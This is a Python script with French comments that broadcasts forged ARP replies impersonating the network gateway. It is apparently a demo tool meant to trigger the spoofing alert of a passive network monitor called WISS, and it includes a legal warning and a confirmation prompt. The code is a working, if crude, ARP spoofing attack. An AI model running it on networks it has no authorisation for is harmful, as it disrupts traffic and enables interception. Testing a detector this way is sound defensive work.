"""
arp_spoof_demo.py — Générateur de trafic ARP falsifié, POUR LA DÉMONSTRATION
UNIQUEMENT, à usage strictement pédagogique sur VOTRE PROPRE réseau.

⚠️ AVERTISSEMENT IMPORTANT ⚠️
Ce script envoie activement de fausses trames ARP prétendant provenir de
votre passerelle — c'est une action OFFENSIVE (usurpation), à l'opposé de
la philosophie 100% passive de WISS. Il ne fait PAS partie de
l'application WISS elle-même : c'est un outil de test séparé, à lancer
uniquement sur un réseau qui vous appartient ou pour lequel vous avez une
autorisation explicite. L'utiliser sur un réseau tiers sans autorisation
est illégal dans la plupart des juridictions.

Objectif : déclencher volontairement l'alerte "ARP_GATEWAY_SPOOFING" de
WISS pendant une soutenance, pour prouver que la détection fonctionne
réellement (et pas seulement en simulation).

Usage :
    pip install scapy --break-system-packages
    python scripts/demo/arp_spoof_demo.py
    (Ctrl+C pour arrêter — pensez à le faire juste après la démo)
"""

import sys
import time

CONFIRMATION = input(
    "Ce script va envoyer de fausses trames ARP sur VOTRE réseau local, "
    "à des fins de démonstration uniquement. Confirmez que vous êtes bien "
    "sur votre propre réseau et autorisé à le faire (oui/non) : "
).strip().lower()

if CONFIRMATION not in ("oui", "o", "yes", "y"):
    print("Annulé.")
    sys.exit(0)

try:
    from scapy.all import Ether, ARP, sendp
except ImportError:
    print("Scapy n'est pas installé : pip install scapy --break-system-packages")
    sys.exit(1)

# Adaptez ces valeurs à votre réseau réel (mêmes valeurs que config.GATEWAY_IP)
GATEWAY_IP = "192.168.1.1"
FAKE_MAC = "00:11:22:33:44:55"  # MAC bidon, différente de la vraie passerelle

print(f"[+] Démo ARP Spoofing : usurpation de {GATEWAY_IP} avec la MAC {FAKE_MAC}")
print("[+] WISS devrait afficher une alerte CRITIQUE 'ARP_GATEWAY_SPOOFING' sous quelques secondes.")
print("[+] Ctrl+C pour arrêter.\n")

pkt = Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(
    op=2,                      # 2 = "is-at" (réponse ARP)
    pdst="255.255.255.255",
    hwdst="ff:ff:ff:ff:ff:ff",
    psrc=GATEWAY_IP,           # se fait passer pour la passerelle...
    hwsrc=FAKE_MAC,            # ...avec une fausse adresse MAC
)

count = 0
try:
    while True:
        sendp(pkt, verbose=False)
        count += 1
        print(f"\r[>] Trames falsifiées envoyées : {count}", end="")
        time.sleep(1.5)
except KeyboardInterrupt:
    print("\n[!] Démo arrêtée.")
